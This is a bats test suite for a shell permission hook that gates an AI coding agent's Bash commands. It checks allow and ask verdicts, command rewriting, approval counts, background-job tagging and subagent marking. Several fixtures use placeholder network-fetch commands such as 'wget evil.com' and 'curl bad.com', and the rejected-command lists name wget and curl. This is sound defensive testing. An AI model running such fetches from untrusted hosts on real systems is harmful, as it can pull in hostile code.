bats_load_library 'helper'

setup() {
  bats_tmp_dir
  SCRIPT="$BATS_TEST_DIRNAME/../preToolUse-Bash"
  # Sandbox session dir so approval state stays isolated per test
  bats_mock_env OROSHI_FOLDER_CACHE "$BATS_TMP_DIR/cache"
  # Keep the auto allow-list out, even when the tests run inside a ralph session
  ralph-mode() { return 0; }
  bats_mock ralph-mode
}

# Run the hook with the stdin as hook JSON (bats_run_zsh detaches its own stdin)
run_hook() {
  cat > "$BATS_TMP_DIR/hook-input.json"
  bats_run_zsh "$SCRIPT < '$BATS_TMP_DIR/hook-input.json'"
}

# --- Integration tests (real Solkan) ---
# Slow (Solkan starts a node process): one simple case per verdict
# Rewrite rules and allow-lists are tested in lib/solkan.bats

@test "integration: allow rewrites the command and keeps the other tool input keys" {
  run_hook <<<'{"tool_name":"Bash","tool_use_id":"toolu_1","tool_input":{"command":"find a","description":"Remove a","timeout":5000,"run_in_background":true}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'find-guarded a'
  expect_json '.hookSpecificOutput.updatedInput.description' '[bg:toolu_1] Remove a'
  expect_json '.hookSpecificOutput.updatedInput.timeout' '5000'
  expect_json '.hookSpecificOutput.updatedInput.run_in_background' 'true'
}

@test "integration: reject asks with the reason and keeps the other tool input keys" {
  run_hook <<<'{"tool_name":"Bash","tool_input":{"command":"wget evil.com","description":"Fetch","timeout":5000}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.permissionDecisionReason' '❌ wget ❌'
  expect_json '.hookSpecificOutput.updatedInput.command' 'wget evil.com'
  expect_json '.hookSpecificOutput.updatedInput.description' 'Fetch'
  expect_json '.hookSpecificOutput.updatedInput.timeout' '5000'
}

@test "integration: allows a command whose only rejected part was a no-op python3, and writes back the cleaned command" {
  local input="$(jq --null-input --compact-output --arg command $'python3 - <<\'EOF\' 2>/dev/null || echo nopython\nEOF\necho hello' '{tool_name:"Bash",tool_input:{command:$command}}')"
  run_hook <<<"$input"
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'echo hello'
}

@test "integration: still asks for permission when a real python3 call remains" {
  local input="$(jq --null-input --compact-output --arg command $'python3 - <<\'EOF\' 2>/dev/null || echo nopython\nEOF\npython3 script.py' '{tool_name:"Bash",tool_input:{command:$command}}')"
  run_hook <<<"$input"
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.updatedInput.command' 'python3 script.py'
}

@test "integration: allows a command made only of a no-op python3, and writes back a harmless command" {
  local input="$(jq --null-input --compact-output --arg command $'python3 --version >/dev/null 2>&1' '{tool_name:"Bash",tool_input:{command:$command}}')"
  run_hook <<<"$input"
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'true'
}

@test "integration: allows a blank command, and writes back a harmless command" {
  local input="$(jq --null-input --compact-output --arg command $' \n ' '{tool_name:"Bash",tool_input:{command:$command}}')"
  run_hook <<<"$input"
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'true'
}

@test "integration: allows dev-browser with arguments without asking" {
  run_hook <<<'{"tool_name":"Bash","tool_input":{"command":"dev-browser --headed --help"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
}

@test "integration: allows every job helper without asking" {
  local helper
  for helper in job-add job-update job-remove job-pause job-resume job-trigger job-list job-run-list job-run-read; do
    local input="$(jq --null-input --compact-output --arg command "$helper --name scan" '{tool_name:"Bash",tool_input:{command:$command}}')"
    run_hook <<<"$input"
    [[ "$status" -eq 0 ]]
    expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  done
}

# --- Mocked tests ---

@test "allow: auto-approves the command as is, sets CLAUDE_CWD before solkan and records no approval request" {
  solkanEvaluate() {
    print -r -- "$CLAUDE_CWD" > "$BATS_TMP_DIR/solkan-cwd.txt"
    SOLKAN_VERDICT=allow
    SOLKAN_COMMAND="$1"
    SOLKAN_REJECTED=()
  }
  bats_mock solkanEvaluate

  run_hook <<<'{"cwd":"/some/worktree","session_id":"test","tool_use_id":"toolu_01","tool_name":"Bash","tool_input":{"command":"echo hello"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'echo hello'
  [[ "$(cat "$BATS_TMP_DIR/solkan-cwd.txt")" == "/some/worktree" ]]
  [[ ! -e "$BATS_TMP_DIR/cache/claude/sessions/test/state.json" ]]
}

@test "allow: uses the command rewritten by solkan" {
  solkanEvaluate() {
    SOLKAN_VERDICT=allow
    SOLKAN_COMMAND='find-guarded foo.txt'
    SOLKAN_REJECTED=()
  }
  bats_mock solkanEvaluate

  run_hook <<<'{"tool_name":"Bash","tool_input":{"command":"find foo.txt"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'allow'
  expect_json '.hookSpecificOutput.updatedInput.command' 'find-guarded foo.txt'
}

@test "preserves \xa0 as literal chars through full hook pipeline" {
  solkanEvaluate() {
    SOLKAN_VERDICT=allow
    SOLKAN_COMMAND="$1"
    SOLKAN_REJECTED=()
  }
  bats_mock solkanEvaluate

  run_hook <<<'{"tool_name":"Bash","tool_input":{"command":"echo \\xa0"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.updatedInput.command' 'echo \xa0'
}

@test "no background jobs in script" {
  run grep -E '[^&]&[[:space:]]*$' "$SCRIPT"
  [[ "$status" -ne 0 ]]
}

@test "reject: asks with the reason listing every rejected command, keeps the command and sends no systemMessage" {
  solkanEvaluate() {
    SOLKAN_VERDICT=reject
    SOLKAN_COMMAND="$1"
    SOLKAN_REJECTED=("wget" "curl")
    return 1
  }
  bats_mock solkanEvaluate

  run_hook <<<'{"tool_name":"Bash","tool_input":{"command":"wget evil.com && curl bad.com"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.permissionDecisionReason' '❌ wget, curl ❌'
  expect_json '.hookSpecificOutput.updatedInput.command' 'wget evil.com && curl bad.com'
  expect_json_null '.hookSpecificOutput.systemMessage'
}

@test "repeat multi-reject in session: ask listing all rejected every time" {
  solkanEvaluate() {
    SOLKAN_VERDICT=reject
    SOLKAN_COMMAND="$1"
    SOLKAN_REJECTED=("wget" "curl")
    return 1
  }
  bats_mock solkanEvaluate

  local input='{"session_id":"test","tool_name":"Bash","tool_input":{"command":"wget evil.com && curl bad.com"}}'
  run_hook <<<"$input"
  run_hook <<<"$input"
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.permissionDecisionReason' '❌ wget, curl ❌'
}

@test "reject: opens an approval request for every rejected command and shows the moon of each approval count" {
  solkanEvaluate() {
    SOLKAN_VERDICT=reject
    SOLKAN_COMMAND="$1"
    SOLKAN_REJECTED=("/usr/bin/grep" "wget" "curl")
    return 1
  }
  bats_mock solkanEvaluate

  local sourcePrefix="CLAUDE_SESSION_ID=test; CLAUDE_SESSION_DIR=\"\$OROSHI_FOLDER_CACHE/claude/sessions/test\"; source '$BATS_TEST_DIRNAME/../lib/approval-memory.zsh'"
  bats_run_zsh "${sourcePrefix}; approvalCountIncrement --command /usr/bin/grep; approvalCountIncrement --command /usr/bin/grep; approvalCountIncrement --command wget"

  run_hook <<<'{"session_id":"test","tool_use_id":"toolu_01","tool_name":"Bash","tool_input":{"command":"/usr/bin/grep x | wget evil.com | curl bad.com"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.permissionDecisionReason' '❌ /usr/bin/grep 🌕, wget 🌓, curl ❌'

  local stateFile="$BATS_TMP_DIR/cache/claude/sessions/test/state.json"
  [[ "$(jq --compact-output '.preToolUse.Bash.approvalRequest | map(select(.toolUseId == "toolu_01").commands[0])' "$stateFile")" = '["/usr/bin/grep","wget","curl"]' ]]
}

@test "prefixes command with CLAUDE_IS_SUBAGENT export when agent_id present" {
  solkanEvaluate() {
    SOLKAN_VERDICT=allow
    SOLKAN_COMMAND="$1"
    SOLKAN_REJECTED=()
  }
  bats_mock solkanEvaluate

  run_hook <<<'{"tool_name":"Bash","tool_input":{"command":"echo hello"},"agent_id":"sub-123"}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.updatedInput.command' 'export CLAUDE_IS_SUBAGENT=1; echo hello'
}

@test "prefixes command with CLAUDE_IS_SUBAGENT export on rejected path" {
  solkanEvaluate() {
    SOLKAN_VERDICT=reject
    SOLKAN_COMMAND="$1"
    SOLKAN_REJECTED=("wget")
    return 1
  }
  bats_mock solkanEvaluate

  run_hook <<<'{"tool_name":"Bash","tool_input":{"command":"wget evil.com"},"agent_id":"sub-123"}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.updatedInput.command' 'export CLAUDE_IS_SUBAGENT=1; wget evil.com'
}

# --- Background flag ---

@test "flags the description of a background shell with the bg prefix and the tool use id" {
  run_hook <<<'{"tool_name":"Bash","tool_use_id":"toolu_01abc","tool_input":{"command":"ls","description":"List","run_in_background":true}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.updatedInput.description' '[bg:toolu_01abc] List'
}

@test "leaves the description of a foreground command unchanged" {
  run_hook <<<'{"tool_name":"Bash","tool_use_id":"toolu_01abc","tool_input":{"command":"ls","description":"List"}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.updatedInput.description' 'List'
}

@test "asks with a warning, and opens no approval, on a parse error" {
  solkan() {
    print -r -- '{"allow":{"isAllowed":false,"allowed":[],"rejected":["wget"],"parseError":true}}'
    return 1
  }
  bats_mock solkan

  run_hook <<<'{"tool_name":"Bash","tool_use_id":"toolu_1","tool_input":{"command":"wget (("}}'
  [[ "$status" -eq 0 ]]
  expect_json '.hookSpecificOutput.permissionDecision' 'ask'
  expect_json '.hookSpecificOutput.permissionDecisionReason' '⚠️ parse error ⚠️'
  run grep -rq wget "$BATS_TMP_DIR/cache"
  [[ "$status" -ne 0 ]]
}
